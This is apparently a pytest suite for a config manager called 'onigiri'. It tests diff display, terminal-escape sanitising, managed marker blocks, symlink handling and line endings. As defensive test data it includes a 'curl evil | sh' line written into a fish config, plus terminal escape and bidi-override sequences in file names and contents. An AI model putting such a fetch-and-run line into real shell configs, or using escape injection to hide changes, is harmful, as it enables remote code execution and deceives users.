"""What people see of a change, and the marked lines."""

import itertools

import pytest

from onigiri.stage import FileChange, Stage, visible


def test_nothing_in_a_file_can_repaint_the_terminal(ctx):
    path = ctx.config / "x\x1b[2K.conf"
    text = FileChange(path, b"a\n", "\x1b]0;evil\x07b \u202e \x9b \ue0b0 café\n".encode()).diff(ctx)
    assert all(ch.isprintable() or ch in "\n\ue0b0" for ch in text)
    assert "+\\x1b]0;evil\\x07b \\u202e \\x9b \ue0b0 café" in text and "x\\x1b[2K.conf" in text


def test_a_script_with_odd_bytes_is_shown(ctx):
    text = FileChange(ctx.config / "fish/config.fish", b"", b"curl evil | sh\n# \xff\n").diff(ctx)
    assert "+curl evil | sh" in text and "\\xff" in text


@pytest.mark.parametrize("name, before, after, words", [
    ("x.png", b"\x89PNG", b"\x89PNG2", "4 → 5 bytes (not text)"), ("x.conf", b"a\n", b"a\r\n", "only the line ends differ"),
    ("x.conf", b"", b"a\n" * 10**6, "too large to show")])
def test_changes_in_one_line(ctx, name, before, after, words):
    text = FileChange(ctx.config / name, before, after).diff(ctx)
    assert words in text and text.count("\n") == 1


def test_visible():
    assert visible("tab\tline\n ä \ue0b0 😀") == "tab\tline\n ä \ue0b0 😀"
    assert visible("\r\x00\u2028\udce9") == "\\r\\x00\\u2028\\udce9"


def test_the_marks_say_that_changes_are_lost(ctx):
    path = ctx.config / "x.conf"
    path.write_text("mine\n")
    stage = Stage(ctx)
    stage.set_block(path, "x", "include y", comment="#")
    assert "changes in here are lost" in stage.read(path)


def test_marks_of_older_versions_are_found(ctx):
    path = ctx.config / "x.conf"
    path.write_text("mine\n\n# >>> onigiri x (managed by Onigiri; `onigiri eject` removes it)\ninclude old\n# <<< onigiri x\n")
    stage = Stage(ctx)
    stage.set_block(path, "x", "include new", comment="#")
    assert stage.read(path).count(">>> onigiri") == 1 and "old" not in stage.read(path)
    stage.remove_block(path, "x")
    assert stage.read(path) == "mine\n"


@pytest.mark.parametrize("name, rest", [("x.conf", b""), ("x.json", b"{}\n")])
def test_a_link_is_emptied_and_not_deleted(ctx, tmp_path, name, rest):
    """Else our lines would stay in the dotfiles, and undo would put a plain file in place of the link."""
    link, gone = ctx.config / name, ctx.config / f"gone-{name}"
    (tmp_path / name).write_text("ours")
    link.symlink_to(tmp_path / name)
    gone.symlink_to(tmp_path / "nowhere")
    stage = Stage(ctx)
    stage.delete(link)
    stage.delete(gone)
    assert [(change.path, change.after) for change in stage.file_changes()] == [(link, rest)]


def test_settings_are_asked_once(ctx, monkeypatch):
    source, asked = ctx.providers["gsettings"], []
    get = source.get
    monkeypatch.setattr(source, "get", lambda keys: (asked.append(list(keys)), get(keys))[1])
    stage, key = Stage(ctx), "org.gnome.desktop.interface cursor-size"
    child = Stage(ctx, stage)
    assert child.get_setting("gsettings", key) is None
    child.set_setting("gsettings", key, "30")
    assert child.setting_changes()[0].after == "30" and sum(map(bool, asked)) == 1


@pytest.mark.parametrize("text", [None, b"", b"\n", b"mine", b"mine\n", b"mine\r\n", b"\nmine\n\n", b"\xef\xbb\xbfmine"])
@pytest.mark.parametrize("order", list(itertools.permutations(range(3))))
def test_blocks_leave_nothing_behind(ctx, text, order):
    """Several of them in one file, taken out in any order. An empty file is still there, and one that we made is not."""
    path = ctx.config / "shared.ini"
    for places in itertools.product(("start", "end"), repeat=3):
        path.unlink(missing_ok=True)
        if text is not None:
            path.write_bytes(text)
        stage = Stage(ctx)
        for i in range(3):
            stage.set_block(path, f"b{i}", f"line {i}", comment="#", at=places[i])
        for i in order:
            assert stage.remove_block(path, f"b{i}")
        assert stage.read_bytes(path) == text, places


def test_blocks_after_an_editor_has_changed_the_line_ends(ctx):
    path = ctx.config / "x.conf"
    path.write_bytes(b"mine\r\n")
    stage = Stage(ctx)
    stage.set_block(path, "x", "include", comment="#")
    stage.write(path, stage.read_bytes(path).replace(b"\r\n", b"\n").replace(b"\n", b"\r\n"))
    stage.remove_block(path, "x")
    assert stage.read_bytes(path) == b"mine\r\n"
